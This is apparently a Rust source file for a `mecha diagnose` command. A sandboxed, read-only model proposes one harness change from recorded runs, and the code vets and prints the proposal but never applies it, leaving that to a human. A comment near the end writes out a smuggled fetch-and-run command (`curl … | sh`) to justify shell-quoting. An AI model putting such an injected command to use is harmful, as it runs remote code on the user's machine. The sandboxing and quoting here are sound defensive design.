//! `mecha diagnose` — read the run corpus and propose one change to try.
//!
//! The stage between `doctor` (something is wrong) and a measurement
//! (did the fix help). It is the only place in this loop a model authors
//! anything, and everything about how it is run is arranged around the fact
//! that it will usually be wrong: the proposal is typed, it carries a
//! prediction, and it is printed with the exact command that would falsify it
//! rather than applied.
//!
//! **This verb does not measure, and does not apply.** Running the arms costs
//! a real model run per case per arm, so making that automatic would put an
//! hour of inference behind a command whose output is a suggestion. The
//! measurement is one line away and the human decides to spend it. The
//! nightly counterpart is `mecha harness ruminate`, which runs the same pass
//! through the same functions below and *does* measure — by counterfactual
//! replay, against the candidate gate, with the judgement recorded.

use crate::{setup, GlobalOpts};
use anyhow::{Context, Result};
use mecha_core::diagnose::{diagnose_system, lifted, parse_proposal, Evidence, Proposal};
use mecha_core::message::Block;
use mecha_core::runlog::{Corpus, Scan};
use mecha_core::session::Session;
use std::collections::BTreeMap;
use std::path::Path;

#[derive(clap::Args, Debug)]
pub struct Args {
    /// Which model's runs to diagnose. Defaults to the model a run here
    /// serves — the router's resident one where the default follows it — and
    /// to whichever has the most runs only when no provider resolves.
    #[arg(long)]
    pub model: Option<String>,

    /// Only sessions started in the last N days.
    #[arg(long)]
    pub days: Option<i64>,

    /// Stop after this many sessions, newest first.
    #[arg(long, short = 'n', default_value_t = 200)]
    pub limit: usize,

    /// Only sessions rooted at this path or beneath it.
    ///
    /// Not `--workspace`: that is the global flag naming the path jail, and
    /// these are opposite questions — where this run may read, versus where
    /// the runs being read from were standing.
    #[arg(long, value_name = "PATH")]
    pub from_workspace: Option<std::path::PathBuf>,

    /// Print the brief the diagnostician would be handed, and stop.
    ///
    /// The cheap way to see what it is reasoning from — and the honest way to
    /// find out that the corpus does not yet say anything, before paying for
    /// a run that would invent something to say.
    #[arg(long)]
    pub dry_run: bool,
}

/// Which model's slice [`corpus_slice`] takes.
///
/// **The model measured is the model in use, never the corpus's largest
/// slice.** A replay names the slice's model on the wire, and on a router a
/// request naming a model loads it: on 2026-10-17 at 04:45Z the nightly took
/// the largest slice — months of runs on `qwen3.6-35b-a3b` — and evicted the
/// owner's resident `qwen3.6-35b-a3b-uncensored` to replay them. Ruminating
/// on the model that answers now is also the right question: a harness change
/// is applied to the runs ahead, not to a model retired from them.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Pick<'a> {
    /// A model the person named (`diagnose --model`); no runs for it is an
    /// error, because they asked about that model and nothing else.
    Named(&'a str),
    /// The model this process serves ([`setup::served_model`]); no runs for
    /// it is an *empty* slice under its name, for the caller to report — a
    /// quiet deferral at 03:30, never a fall back to another model.
    Served(&'a str),
    /// Nothing named and nothing resolvable: whichever slice has the most
    /// runs. Kept only for `diagnose`, which replays nothing and so loads
    /// nothing, on a machine whose provider will not build (no key, say) —
    /// the brief can still be read with `--dry-run`.
    Largest,
}

/// The pure half of [`corpus_slice`]: one model's slice out of `by_model`.
pub fn pick_slice(by_model: &BTreeMap<String, Corpus>, pick: Pick<'_>) -> Result<(String, Corpus)> {
    match pick {
        Pick::Named(want) => {
            let slice = by_model
                .get(want)
                .with_context(|| format!("no recorded runs for model `{want}`"))?;
            Ok((want.to_string(), slice.clone()))
        }
        Pick::Served(want) => Ok((
            want.to_string(),
            by_model.get(want).cloned().unwrap_or_default(),
        )),
        Pick::Largest => {
            let (model, slice) = by_model
                .iter()
                .max_by_key(|(_, c)| c.len())
                .context("the corpus holds no model's runs")?;
            Ok((model.clone(), slice.clone()))
        }
    }
}

/// Scan the run corpus and pick one model's slice — one model, because a rate
/// blended across two describes neither. `Ok(None)` means the corpus holds no
/// recorded outcomes at all, which callers report in their own register: an
/// error at a terminal, a quiet skip at 03:30. Two emptinesses are *not*
/// that, on either path, and return an error instead: a store with
/// transcripts it could not read, and a store holding only smoke-test
/// sessions the diagnosis excludes — a rotting store and a filter working
/// are findings, and at 03:30 a non-zero exit is the register they get.
/// A third, `Ok(Some(_))` with an *empty* slice, is [`Pick::Served`]'s: the
/// served model has no runs yet, and every caller checks `is_empty()` before
/// reading the slice — its `sessions_read` is not the store's.
pub fn corpus_slice(
    want: Pick<'_>,
    days: Option<i64>,
    limit: usize,
    workspace: Option<std::path::PathBuf>,
) -> Result<Option<(String, Corpus, usize)>> {
    let dir = Session::default_dir()?;
    let since = days.map(|d| chrono::Utc::now() - chrono::Duration::days(d));
    // Canonicalized, or the filter compares a path the user typed against
    // paths the store recorded canonically — `~/.mecha/work/../work/morning`
    // and a trailing slash both match nothing, silently. A path that does not
    // resolve is reported and refused rather than quietly matching nothing:
    // the flag scopes an unattended nightly, and a typo that reads as "no runs
    // recorded" defers the night for a reason nobody can see.
    let workspace = resolve_workspace_filter(workspace)?;
    let corpus = Corpus::scan(
        &dir,
        &Scan {
            max_sessions: Some(limit),
            since,
            workspace: workspace.clone(),
            // A diagnosis over smoke tests would send a change at code that
            // was only ever exercised by a test. The same admission is
            // applied to the measurement half's episode draw
            // (`harness_probe`'s `Scan::admits`), so both halves of one
            // night see one population; the surface filter is not exposed
            // on either, because a candidate is measured against every
            // surface it will run in.
            kind: None,
            include_tests: false,
            // Experiment sessions belong to their trial home's readers (D13).
            include_experiments: mecha_core::experiment::in_experiment_home(),
            // Fitness is the owner's usage: a driven run's failures are the
            // driver's ledger, and how diagnosis may read them is
            // `DRIVER-DESIGN.md` D2's question, not this default's.
            include_driven: false,
        },
    )?;
    let sessions_read = corpus.sessions_read;
    if corpus.is_empty() {
        // "Nothing matched this filter" and "nothing has been recorded" are
        // opposite findings, and returning the same `None` for both made a
        // prefix miss indistinguishable from an empty store. A dash is never
        // zero — and the caller cannot recover the distinction, because by
        // here the filter has already been applied.
        if let Some(w) = &workspace {
            // **Three outcomes, not two**, and the first two rounds of this
            // branch got the count wrong in both directions. `sessions_read`
            // increments *after* the workspace filter and *before* rows are
            // pushed, so it is the discriminator: zero means nothing was
            // rooted there, non-zero means sessions were and none of them
            // recorded an outcome. A draft removed the number as meaningless
            // — it is the meaningful one — after an earlier draft printed it
            // as a store total, which it is not.
            //
            // Live on 2026-08-31: `~/.mecha/work/frontdoor` held 13 sessions
            // and no outcomes, and was reported as "the filter matched
            // nothing" — the wrong finding, on the branch whose subject is
            // not conflating two zeros.
            // A third zero, and the last one this branch found: `scan` counts
            // a session as read only *after* `outcomes_attributed` succeeds,
            // so a torn transcript lands in `unreadable` and leaves
            // `sessions_read` at nought. Reporting that as "the filter matched
            // nothing" turns a rotting store into a typo. `unreadable` exists
            // for exactly this and its own doc says so — an unreadable store
            // is a finding, not an empty queue.
            if sessions_read == 0 && corpus.unreadable > 0 {
                anyhow::bail!(
                    "no readable sessions are rooted under {}, and {} transcript(s) in the \
                     store could not be read at all — which is a damaged store rather than a \
                     filter that matched nothing. `mecha doctor` reports on the session \
                     store.",
                    w.display(),
                    corpus.unreadable
                );
            }
            // The fourth zero, and the one the smoke-test mark created:
            // every session rooted here was recorded as a test and the
            // diagnosis excludes those by design, so this is the filter
            // working — not a prefix typo, and not an empty store (found
            // on review, after CLAUDE.md started telling smoke tests to
            // set the mark). After the unreadable finding, never ahead of
            // it: a rotting store must not read as a filter working
            // (found on the next review pass).
            if sessions_read == 0 && !excluded_marks(&corpus).is_empty() {
                anyhow::bail!(
                    "the only sessions rooted under {} are {}, which the diagnosis excludes — a \
                     candidate is measured against real use, and there is none here yet.",
                    w.display(),
                    excluded_marks(&corpus)
                );
            }
            if sessions_read == 0 {
                anyhow::bail!(
                    "no sessions are rooted under {} — the filter matched nothing, which is \
                     not the same as an empty store. `mecha diagnose --dry-run` without \
                     --from-workspace lists the workspaces that do have runs.",
                    w.display()
                );
            }
            anyhow::bail!(
                "{sessions_read} session(s) are rooted under {}, and none of them recorded a \
                 finished run — so there is nothing to diagnose from, which is a different \
                 finding from the filter matching nothing. A session records an outcome only \
                 when a run completes under it.",
                w.display()
            );
        }
        // The same order as the `--from-workspace` arm: a rotting store
        // outranks a filter working, so the unreadable finding comes first
        // (found on review as an asymmetry between the two arms).
        if sessions_read == 0 && corpus.unreadable > 0 {
            anyhow::bail!(
                "no readable sessions recorded an outcome, and {} transcript(s) in the store \
                 could not be read at all — a damaged store rather than an empty one. `mecha \
                 doctor` reports on the session store.",
                corpus.unreadable
            );
        }
        if !excluded_marks(&corpus).is_empty() && sessions_read == 0 {
            anyhow::bail!(
                "the store holds only {}, which the diagnosis excludes — nothing recorded as \
                 real use yet.",
                excluded_marks(&corpus)
            );
        }
        return Ok(None);
    }
    let (model, slice) = pick_slice(&corpus.by_model(), want)?;
    Ok(Some((model, slice, sessions_read)))
}

/// The marked sessions an empty diagnosis excluded, named by what marked
/// them: a store of only driven runs must read as the filter working, never
/// as a prefix typo (`DRIVER-DESIGN.md` D1, found on review of #848).
fn excluded_marks(corpus: &Corpus) -> String {
    let mut parts = Vec::new();
    if corpus.hidden_tests > 0 {
        parts.push(format!(
            "{} smoke-test session(s) (`MECHA_SESSION_KIND=test`)",
            corpus.hidden_tests
        ));
    }
    if corpus.hidden_experiments > 0 {
        parts.push(format!(
            "{} experiment session(s) (trial runs, or ones marked with `sessions mark`)",
            corpus.hidden_experiments
        ));
    }
    if corpus.hidden_driven > 0 {
        parts.push(format!(
            "{} driven session(s) (`MECHA_SESSION_KIND=driven`, another agent's runs)",
            corpus.hidden_driven
        ));
    }
    parts.join(" and ")
}

/// Build the evidence brief for one model's slice: counters, plus doctor's
/// own findings about runs and triggers — machine-authored text, the only
/// prose in the brief — plus whatever history the caller wants the
/// diagnostician to not re-derive.
pub fn evidence_for(
    model: &str,
    slice: &Corpus,
    history: &[mecha_core::harness::HarnessCandidate],
    cfg: &mecha_core::config::Config,
) -> Evidence {
    let mut evidence = Evidence::of(model, slice);
    if let Ok(home) = mecha_core::work::mecha_home() {
        for finding in mecha_core::doctor::examine(&home, chrono::Utc::now())
            .into_iter()
            .filter(|f| f.component == "runs" || f.component == "triggers")
        {
            evidence
                .findings
                .push(format!("{} — {}", finding.summary, finding.detail));
        }
    }
    // Grouped against this brief's own counters: a no-headroom rejection is
    // held exactly while the metric it predicted is still at zero here.
    let headroom: Vec<(mecha_core::candidate::Metric, bool)> = evidence
        .metrics
        .iter()
        .map(|(m, _, with)| (*m, *with > 0))
        .collect();
    evidence.history = history_lines(history, |m| headroom.iter().any(|(k, has)| *k == m && *has));
    evidence.compact_at_fraction = compact_at_fraction(slice);
    // The stage lever: a trial home whose config withholds the sensors gets
    // a brief without them. The config is the caller's, loaded with `?`, so
    // an unreadable one fails the verb rather than handing an arm that
    // named the lever off the sensors anyway under a hash that says it did
    // not (found on review).
    if cfg.agent.sensors_in_brief {
        evidence
    } else {
        evidence.without_sensors()
    }
}

/// The fraction of the context window at which compaction fires for the runs
/// in this slice, when it is knowable.
///
/// **The provider comes from the corpus, not from the default.** The slice is
/// keyed by model and every `RunRow` records the provider that served it, so
/// looking the window up on `cfg.provider(None)` would divide this model's
/// token threshold by a different model's window — 40 000 against a 65 536
/// window reads as 61%, against a 200 000 window as 20%, and only one of
/// those describes the runs being diagnosed. A slice whose rows disagree
/// about the provider yields `None`: there is no single threshold to name.
///
/// **`None` whenever there is no fraction to report — which is not the same
/// set as `AgentConfig::compact_at` returning `None`.** With neither
/// `compact_at_tokens` nor a window there is no threshold at all, and an
/// earlier draft returned `Some(COMPACT_FRACTION)` there — printing
/// "compaction fires at 66.0% ... never needed, NOT disabled" for a
/// configuration in which it is genuinely disabled. With an explicit
/// `compact_at_tokens` and no window, `compact_at` returns `Some(n)` and
/// compaction IS on; what is missing is the denominator, so there is no
/// fraction to put beside a pressure reading. Both yield `None` here, for
/// two different reasons, and conflating them was the earlier wording.
///
/// Still the *currently configured* threshold rather than the one each run
/// used. `RunConfig` does record `compact_at_tokens` per session, so a
/// per-row threshold is reachable and is the better answer; it is not this
/// change, and the brief says "fires at" rather than "fired at" so the
/// sentence stays true of the corpus as configured now.
fn compact_at_fraction(slice: &Corpus) -> Option<f64> {
    compact_at_fraction_of(&mecha_core::config::Config::load_global().ok()?, slice)
}

/// [`compact_at_fraction`] against an explicit config, so the branch that
/// decides whether the reassuring sentence appears at all is testable.
///
/// Split out on review: the renderer had five tests and this function had
/// none, and it *could not* get one while it loaded the config itself. Its
/// own doc records that an earlier draft got one of these branches wrong in
/// the direction that prints "never needed, NOT disabled" for a config where
/// compaction is genuinely off — the exact regression nothing would have
/// caught.
fn compact_at_fraction_of(cfg: &mecha_core::config::Config, slice: &Corpus) -> Option<f64> {
    // One provider, or nothing to name.
    let mut providers = slice.rows.iter().map(|r| r.provider.as_str());
    let provider_name = providers.next()?;
    if providers.any(|p| p != provider_name) {
        return None;
    }
    let (_, provider) = cfg.provider(Some(provider_name)).ok()?;
    let window = provider.context_window;

    match cfg.agent.compact_at_tokens {
        // Derived: the threshold *is* the fraction — but only when there is
        // a window for it to be a fraction of.
        None => window.map(|_| mecha_core::config::AgentConfig::COMPACT_FRACTION),
        Some(tokens) => {
            let window = window?;
            (window > 0).then(|| tokens as f64 / window as f64)
        }
    }
}

/// The checkout the diagnostician may read, if one is configured and present.
///
/// Global config only, by construction — `[harness]` is stripped from project
/// layers — and re-read here rather than taken from the caller's `Prepared`,
/// because this decides the workspace that `prepare` is then called with.
///
/// A configured directory that is missing is reported and then treated as
/// absent, not as a hard failure: a nightly that stops entirely because a
/// checkout moved is worse than one that diagnoses from counters and says it
/// did. What must never happen is the third thing — proceeding while the
/// prompt still claims the source is readable.
fn source_dir() -> Result<(Option<std::path::PathBuf>, Option<std::path::PathBuf>)> {
    let cfg = mecha_core::config::Config::load_global()?;
    // The middle term of `prepare_tools`' own fallback, handed back so the
    // caller can mirror it exactly. Skipping it was review's finding: the jail
    // resolved here was `configured → global.workspace → cwd` while
    // `setup.rs` resolves `opts.workspace → cfg.tools.workspace → cwd`, and
    // with `global_config_only` pinned a global `[tools] workspace` is
    // precisely the reachable difference — so the prompt could name a
    // directory the jail would refuse, or claim blindness on a run whose
    // `fs_read` reached the source. This PR's own bug, in both directions, one
    // fallback term down.
    let tools_workspace = cfg.tools.workspace.clone();
    let Some(dir) = cfg.harness.source_dir else {
        return Ok((None, tools_workspace));
    };
    match dir.canonicalize() {
        Ok(dir) if dir.is_dir() => Ok((Some(dir), tools_workspace)),
        _ => {
            eprintln!(
                "mecha: [harness] source_dir names {}, which is not a readable \
                 directory — diagnosing from counters alone",
                dir.display()
            );
            Ok((None, tools_workspace))
        }
    }
}

/// Resolve a `--from-workspace` to the form the store recorded.
///
/// **One place, because two callers compare against the same recorded paths
/// and only one of them was resolving.** `corpus_slice` canonicalized
/// internally and threw the result away; `ruminate` then handed the raw clap
/// value to `draw_episodes`, so a relative path, a `..` component or a
/// symlinked home scoped the *brief* and matched nothing in the *draw* — and
/// the candidate was staged "no replayable sessions recorded", which is the
/// wrong finding and the same two-zeros conflation the bail-out below exists
/// to stop. Found in review, in the fix for that conflation.
///
/// A path that does not resolve is an error rather than a filter that matches
/// nothing, for the same reason: on the unattended path a typo would otherwise
/// defer the night silently.
pub fn resolve_workspace_filter(
    workspace: Option<std::path::PathBuf>,
) -> Result<Option<std::path::PathBuf>> {
    match workspace {
        None => Ok(None),
        Some(w) => Ok(Some(w.canonicalize().with_context(|| {
            format!(
                "--from-workspace {} does not resolve to a directory",
                w.display()
            )
        })?)),
    }
}

/// Does this directory actually hold this program's source and documentation?
///
/// Asked of the directory rather than inferred from config, for the reason
/// every other "ask the artifact" check here exists: a path in a config file
/// is a claim about the filesystem, and the filesystem is available. Two
/// markers rather than one so a directory that merely *contains* a `docs/`
/// does not pass.
fn holds_source(dir: &Path) -> bool {
    dir.join("mecha-core").join("src").is_dir() && dir.join("docs").is_dir()
}

/// What one diagnostic pass produced.
pub struct Diagnosis {
    /// The model's full reply, reasoning included.
    pub reply: String,
    pub outcome: DiagnosisOutcome,
}

pub enum DiagnosisOutcome {
    /// It declined to propose, or wrote a block that could not be measured.
    /// Both are better than a change nobody can falsify.
    NoProposal,
    /// Refused: the proposal reproduced a run of words from what it read.
    /// The quoted run rides along for the human-facing explanation.
    Quoted {
        run: String,
    },
    /// Refused: the brief showed episodes and the proposal did not cite a
    /// moment in one of them (P9) — refused before any measurement is paid
    /// for, and never recorded, like a quoted one.
    Uncited {
        why: String,
    },
    Proposal(Proposal),
}

/// The diagnostician's narrowed options: read-only, no outbox, no learned
/// rules, no past appraisals, no success examples, global config only.
///
/// A function so the narrowing is testable without a provider.
/// `no_past_appraisals` is the holdout half of row 2f (R38): the brief carries
/// the draw's remainder only, and `goal_context` is a second reader of the
/// same store with no holdout filter, so it is off here as `no_learned_rules`
/// is — "the confirming slice is one its author never read about" holds for
/// the run, not only for the brief (found on review of #329).
/// `no_success_examples` is the same argument one store over (2e-4b-1): a
/// success example names a session and its tool sequence, read through
/// `goal_context` with no holdout filter, and a held-out episode can be one.
fn diagnostician_opts(
    global: &GlobalOpts,
    system: String,
    workspace: Option<std::path::PathBuf>,
) -> GlobalOpts {
    GlobalOpts {
        read_only: true,
        yes: false,
        system: Some(system),
        no_outbox: true,
        no_learned_rules: true,
        no_past_appraisals: true,
        no_success_examples: true,
        // Its run reads other sessions' records: not a run to appraise.
        no_in_run_appraisal: true,
        global_config_only: true,
        workspace,
        ..global.clone()
    }
}

/// Run the diagnostician once over an evidence brief and vet what came back.
///
/// One code path for `mecha diagnose` and the nightly, because two spellings
/// of "read-only, no outbox, no learned rules" is how one of them silently
/// stops being true.
pub async fn run_diagnostician(global: &GlobalOpts, evidence: &Evidence) -> Result<Diagnosis> {
    // The diagnostician's most useful input is this repository's own
    // documentation, which records why each mechanism exists and is what stops
    // a proposal unpicking something load-bearing. Reaching it takes an
    // explicit grant, because "wherever the caller is standing" was not one:
    // the nightly stands in `~/.mecha/work/ruminate/`, on purpose and for a
    // good reason, and that directory is empty.
    //
    // **The jail root and the config root are separated here rather than
    // reconciled.** `scripts/ruminate.sh` refuses to stand in a checkout so
    // that a project's `mecha.toml` never gets in front of an unattended run,
    // and that refusal is right. But `prepare_tools` discovers config from the
    // *cwd* and roots the jail at the *workspace*, so the two were never the
    // same question. Standing outside, pointing the workspace in, and pinning
    // `global_config_only` gets the documentation without the project layer —
    // and pins it belt-and-braces, so this holds even if someone later runs
    // the nightly from a checkout by hand.
    // **The grant is the jail root, not the config key**, and keying the
    // prompt off the key was this PR's own bug reflected. Configured, the
    // sighted paragraph over-claimed; unconfigured, the blind one under-claims
    // — `mecha diagnose` run by hand from the checkout gets a working
    // `fs_read` over the source while being told it cannot read anything and
    // forbidden from naming a key the brief did not name first. Both are a
    // prompt disagreeing with the surface it was given.
    //
    // So resolve the root the way `prepare_tools` will, then *ask the
    // directory* whether it holds the source rather than inferring it from
    // which branch produced the path. That is the same move as `/props` and
    // `--json` elsewhere here: the artifact answers, config does not get to
    // assert. A `source_dir` pointed somewhere wrong is caught by it too.
    let (configured, tools_workspace) = source_dir()?;
    // Mirrors `setup::prepare_tools` exactly — `opts.workspace` (which is
    // `configured` or the caller's), then `[tools] workspace`, then the cwd.
    // Any term dropped here is a term where the prompt and the jail disagree.
    // **`--workspace` first, then `[harness] source_dir`.** A flag losing to
    // config inverts the layering every other command follows, and made
    // `--workspace` a silent no-op for this one. The nightly passes no flag,
    // so it costs the unattended path nothing.
    //
    // This order and `opts.workspace` below must move together; the `ensure!`
    // after `prepare` is what makes it impossible for them to drift apart
    // quietly.
    let jail = global
        .workspace
        .clone()
        .or_else(|| configured.clone())
        .or(tools_workspace)
        .or_else(|| std::env::current_dir().ok());
    let source = jail
        .as_deref()
        .filter(|d| holds_source(d))
        .map(Path::to_path_buf);
    let opts = diagnostician_opts(
        global,
        diagnose_system(source.as_deref()),
        global.workspace.clone().or_else(|| configured.clone()),
    );
    let prepared = setup::prepare(&opts, false).await?;
    // **The jail above is a hand-copy of `prepare_tools`' fallback chain, and
    // `prepared.workspace` is the ground truth.** Review caught that copy one
    // term short mid-branch — it omitted `[tools] workspace` — which is
    // precisely this PR's own bug: a prompt describing a directory that is not
    // the one the run can read. A copy that drifts silently would reintroduce
    // it, so the copy is checked against the original rather than trusted.
    //
    // An error rather than a warning: the system prompt is already built from
    // `jail` and describes what the model may read. Running anyway means
    // running with a prompt that is wrong about the surface, which is the
    // failure this whole branch exists to remove — and the nightly is not
    // `set -e`, so a refusal here defers one night loudly instead of
    // diagnosing from a false premise every night quietly.
    if let Some(jail) = &jail {
        let resolved = jail.canonicalize().unwrap_or_else(|_| jail.clone());
        anyhow::ensure!(
            resolved == prepared.workspace,
            "the diagnostician's prompt was built for {} but the path jail resolved to {} — \
             `run_diagnostician` mirrors `setup::prepare_tools`' workspace fallback by hand \
             and the two have drifted. Fix the copy; do not diagnose from a prompt that is \
             wrong about what can be read.",
            resolved.display(),
            prepared.workspace.display()
        );
    }
    match (&source, &configured) {
        (Some(dir), _) => eprintln!("reading source and docs from {}", dir.display()),
        // Configured and yet not holding the source: the loudest of the three,
        // because it is the case where someone believes the grant is in place.
        (None, Some(dir)) => eprintln!(
            "mecha: [harness] source_dir names {}, which does not look like a checkout \
             of this program (no `mecha-core/src` and `docs` under it) — diagnosing from \
             counters alone",
            dir.display()
        ),
        (None, None) => eprintln!(
            "no source checkout reachable from the path jail — diagnosing from counters \
             alone, and the prompt says so rather than claiming otherwise"
        ),
    }

    eprintln!(
        "diagnosing {} run(s) of `{}` · {} ({})",
        evidence.runs, evidence.model, prepared.model, prepared.provider_name
    );

    let (_, provider_cfg) = prepared.config.provider(global.provider.as_deref())?;
    let provider = mecha_core::provider::build(provider_cfg)?;
    let applicability = if provider.supports_effort() {
        "The provider adapter supports effort."
    } else {
        "The provider adapter ignores effort. Do not propose effort changes: they cannot affect a run."
    };
    // Through `Evidence::conversation`, which opens it carrying private data
    // when a clean appraisal rides in the brief (row 2f): the interlock knows
    // only what the conversation's taint tells it.
    let mut convo = evidence.conversation(&format!("{}\n{applicability}", evidence.instruction()));
    let outcome = prepared.agent.run(&mut convo, None).await?;

    let Some(mut proposal) = parse_proposal(&outcome.text) else {
        return Ok(Diagnosis {
            reply: outcome.text,
            outcome: DiagnosisOutcome::NoProposal,
        });
    };
    // `check_citation` also drops a citation when the brief showed nothing
    // to cite.
    if let Err(why) = evidence.check_citation(&mut proposal) {
        return Ok(Diagnosis {
            reply: outcome.text,
            outcome: DiagnosisOutcome::Uncited { why },
        });
    }

    // What it read, so a lifted sentence can be caught. Every tool result in
    // the conversation — the source it opened, the pages it fetched, the
    // searches it ran — and, through `lifted`, the appraisals its brief
    // carried (row 2f): one check over one list of sources.
    // And what any program it ran read (`CODE-MODE-DESIGN.md` §7): a handle's
    // bytes never enter a result, but a program can `peek` them into one, or
    // lift them a pass at a time. A child's too, `trusted_output` or not:
    // this check refuses, so more sources only ever catch more.
    let sources: Vec<String> = convo
        .messages
        .iter()
        .flat_map(|m| &m.content)
        .filter_map(|b| match b {
            Block::ToolResult { content, .. } => Some(content.clone()),
            _ => None,
        })
        .collect();
    // Borrowed, not copied: one run's raw reads, which the loop holds only
    // for the run that made them.
    let refs: Vec<&str> = sources
        .iter()
        .map(String::as_str)
        .chain(convo.program_calls.iter().filter_map(|p| p.text()))
        .collect();
    let quoted = lifted(&proposal, &refs, evidence);

    Ok(Diagnosis {
        reply: outcome.text,
        outcome: match quoted {
            Some(run) => DiagnosisOutcome::Quoted { run },
            None => DiagnosisOutcome::Proposal(proposal),
        },
    })
}

pub async fn execute(global: &GlobalOpts, args: Args) -> Result<()> {
    // Resolved best-effort: a provider that will not build still leaves the
    // brief readable (`Pick::Largest`), and the diagnostician run that needs
    // it reports the failure in its own words.
    let served = match &args.model {
        Some(_) => None,
        None => setup::served_model(global).ok(),
    };
    let pick = match (&args.model, &served) {
        (Some(m), _) => Pick::Named(m),
        (None, Some(s)) => Pick::Served(s),
        (None, None) => Pick::Largest,
    };
    let Some((model, slice, _)) =
        corpus_slice(pick, args.days, args.limit, args.from_workspace.clone())?
    else {
        let dir = Session::default_dir()?;
        anyhow::bail!(
            "no recorded run outcomes in {} — outcomes are recorded from the release that \
             added the record, so the corpus fills as you use it",
            dir.display(),
        );
    };
    anyhow::ensure!(
        !slice.is_empty(),
        "no recorded runs on `{model}`, the model a run here serves{} — `--model` names \
         another model's runs to diagnose",
        args.from_workspace
            .as_deref()
            .map(|w| format!(", under {}", w.display()))
            .unwrap_or_default()
    );

    // The interactive verb shows history too: a person about to spend a
    // measurement deserves to know what already failed one.
    let history = harness_history().unwrap_or_default();
    let cfg = mecha_core::config::Config::load_global()?;
    let evidence = evidence_for(&model, &slice, &history, &cfg);

    if args.dry_run {
        println!("{}", evidence.brief());
        return Ok(());
    }

    let diagnosis = run_diagnostician(global, &evidence).await?;
    println!("{}\n", diagnosis.reply.trim());

    match diagnosis.outcome {
        DiagnosisOutcome::NoProposal => {
            println!(
                "no proposal — the diagnostician either found nothing worth changing or wrote a \
                 block that could not be measured. Both are better than a change nobody can \
                 falsify."
            );
        }
        DiagnosisOutcome::Quoted { run } => {
            println!("── proposal ──");
            println!(
                "REFUSED: the proposal reproduces what it read — \"{run}\". A conclusion drawn \
                 from a source is a proposal; a sentence lifted from one is the source's, and a \
                 sentence in the prompt prefix is the longest-lived thing in this system."
            );
        }
        DiagnosisOutcome::Uncited { why } => {
            println!("── proposal ──");
            println!("REFUSED: {why}");
        }
        DiagnosisOutcome::Proposal(proposal) => {
            println!("── proposal ──");
            println!("class:     {:?}", proposal.class);
            println!("change:    {}", proposal.change);
            println!("predicts:  lower {:?}", proposal.metric);
            println!("because:   {}", proposal.rationale);

            println!("\nnothing to do here yet — measure it:");
            // Shell-quoted, because `change` is model-authored and the
            // diagnostician runs with `web_search` and `http_fetch`: a
            // proposal that clears the reproduction check can still carry
            // shell metacharacters, and this line is printed to be pasted.
            // `max_turns=40; curl … | sh #` reads as a plausible command
            // otherwise.
            println!(
                "  mecha eval --ab-config {} eval/cases.jsonl",
                shell_quote(&proposal.change)
            );
            println!(
                "\nthat runs the case set twice and judges the difference against a holdout — \
                 or `mecha harness ruminate` measures it against replayed sessions overnight. \
                 Until one of them does, this is a guess: automated failure attribution is \
                 right about which step failed roughly one time in seven, which is exactly why \
                 nothing here is applied."
            );
        }
    }
    Ok(())
}

/// Every earlier candidate, oldest first, for the brief. Best-effort: a
/// missing store is an empty history, not an error.
pub fn harness_history() -> Result<Vec<mecha_core::harness::HarnessCandidate>> {
    mecha_core::harness::HarnessStore::open_default()?.all()
}

/// The brief's history: **one entry per change**, newest 20 changes.
///
/// One line per *record* made the brief contradict itself once a retry was
/// honoured — the same change under "you may propose one again" from its
/// old record and under "waiting on a person" from the new one, while the
/// re-derivation check refused it (found on review of #717). So a change
/// shows the record that decides it, by the same
/// [`HarnessCandidate::forbids_retry`] the check reads: the newest record
/// that forbids a retry if any does, else the newest record.
///
/// The reason rides on the line as context, bounded — never the
/// instruction: what may be done with the change comes from the verdict.
///
/// [`HarnessCandidate::forbids_retry`]: mecha_core::harness::HarnessCandidate::forbids_retry
pub fn history_lines(
    all: &[mecha_core::harness::HarnessCandidate],
    has_headroom: impl Fn(mecha_core::candidate::Metric) -> bool,
) -> Vec<mecha_core::diagnose::PastCandidate> {
    const REASON_CHARS: usize = 160;
    // Newest first, so the first record seen of a change is its newest.
    let mut order: Vec<String> = Vec::new();
    let mut decides: std::collections::HashMap<String, &mecha_core::harness::HarnessCandidate> =
        std::collections::HashMap::new();
    for c in all.iter().rev() {
        let key = mecha_core::harness::canonical_change(&c.change);
        let forbids = c.forbids_retry(has_headroom(c.metric));
        match decides.get(&key) {
            None => {
                order.push(key.clone());
                decides.insert(key, c);
            }
            Some(kept) if forbids && !kept.forbids_retry(has_headroom(kept.metric)) => {
                decides.insert(key, c);
            }
            Some(_) => {}
        }
    }
    // A setting held by a record keeps its newest holder in the brief, and no
    // other value of it is shown as one to propose: the check refuses them
    // ([`mecha_core::harness::setting_holders`]), so a line under "you may
    // propose one again" would be the brief inviting what the loop refuses.
    let holders = mecha_core::harness::setting_holders(all);
    order.retain(|key| {
        let c = decides[key];
        let held_elsewhere = mecha_core::harness::setting_of(&c.change)
            .and_then(|s| holders.iter().find(|h| h.held_setting() == Some(s)))
            .is_some_and(|h| {
                mecha_core::harness::canonical_change(&h.change)
                    != mecha_core::harness::canonical_change(&c.change)
            });
        !(held_elsewhere && c.history_verdict().may_repropose())
    });
    order.truncate(20);
    // The holders survive the window: truncated out, the instruction not to
    // propose another value would vanish while the check still refused one.
    // At most one per setting in the closed set, so it stays bounded.
    for key in holders
        .iter()
        .map(|h| mecha_core::harness::canonical_change(&h.change))
    {
        if !order.contains(&key) && decides.contains_key(&key) {
            order.push(key);
        }
    }
    order.reverse();
    order
        .iter()
        .map(|key| {
            let c = decides[key];
            let line = match c.reason.as_deref() {
                Some(why) => {
                    let mut short: String = why.chars().take(REASON_CHARS).collect();
                    if why.chars().count() > REASON_CHARS {
                        short.push('…');
                    }
                    format!("{key} ({:?}) — {short}", c.class)
                }
                None => format!("{key} ({:?})", c.class),
            };
            mecha_core::diagnose::PastCandidate {
                verdict: c.history_verdict(),
                line,
            }
        })
        .collect()
}

/// Single-quote a value for a shell, so a printed command cannot become a
/// different command. POSIX-portable: end the quoted run, emit an escaped
/// quote, start a new one.
pub fn shell_quote(value: &str) -> String {
    if !value.is_empty()
        && value
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || "=_-./:".contains(c))
    {
        return value.to_string();
    }
    format!("'{}'", value.replace('\'', "'\\''"))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn record(
        id: &str,
        change: &str,
        status: &str,
        rejection: Option<mecha_core::harness::Rejection>,
    ) -> mecha_core::harness::HarnessCandidate {
        mecha_core::harness::HarnessCandidate {
            id: id.into(),
            created_at: "2026-10-19T00:00:00Z".into(),
